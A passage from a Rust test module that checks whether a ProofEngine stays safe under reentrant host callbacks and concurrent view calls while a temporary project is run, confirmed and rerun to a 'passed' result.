            engine: Mutex<Option<Arc<ProofEngine>>>,
            views_from_callbacks: AtomicUsize,
        }
        impl Host for ReentrantHost {
            fn try_take_slot(&self, _id: &str, owner: &str) -> Result<(), crate::heavy::Reason> {
                if let Some(e) = self.engine.lock().unwrap().clone() {
                    let _ = e.view(Path::new(owner), None);
                    self.views_from_callbacks.fetch_add(1, Ordering::SeqCst);
                }
                Ok(())
            }
            fn release_slot(&self, _id: &str) {}
            fn changed(&self, cwd: &str) {
                if let Some(e) = self.engine.lock().unwrap().clone() {
                    let _ = e.view(Path::new(cwd), None);
                    self.views_from_callbacks.fetch_add(1, Ordering::SeqCst);
                }
            }
        }

        let proj = tempfile::tempdir().unwrap();
        let support = tempfile::tempdir().unwrap();
        make_project(proj.path(), "echo ok");

        let host = Arc::new(ReentrantHost {
            engine: Mutex::new(None),
            views_from_callbacks: AtomicUsize::new(0),
        });
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host.clone()));
        *host.engine.lock().unwrap() = Some(Arc::clone(&engine));

        let unconfirmed = engine.run(proj.path(), None, false).unwrap();
        assert_eq!(unconfirmed.overall, "notRun");

        let id = unconfirmed.discovered[0].id.clone();
        let confirmed = engine.confirm(proj.path(), &[id]).unwrap();
        assert_eq!(confirmed.confirmed.len(), 1);

        let e1 = Arc::clone(&engine);
        let p1 = proj.path().to_path_buf();
        let viewer = std::thread::spawn(move || {
            for _ in 0..15 {
                let _ = e1.view(&p1, None);
            }
        });
        let _ = engine.run(proj.path(), None, false).unwrap();
        let _ = engine.run(proj.path(), None, false).unwrap();
        viewer.join().unwrap();

        let done = wait_done(&engine, proj.path());
        assert_eq!(done.overall, "passed");
        assert!(host.views_from_callbacks.load(Ordering::SeqCst) > 0);
        *host.engine.lock().unwrap() = None;
    }
}
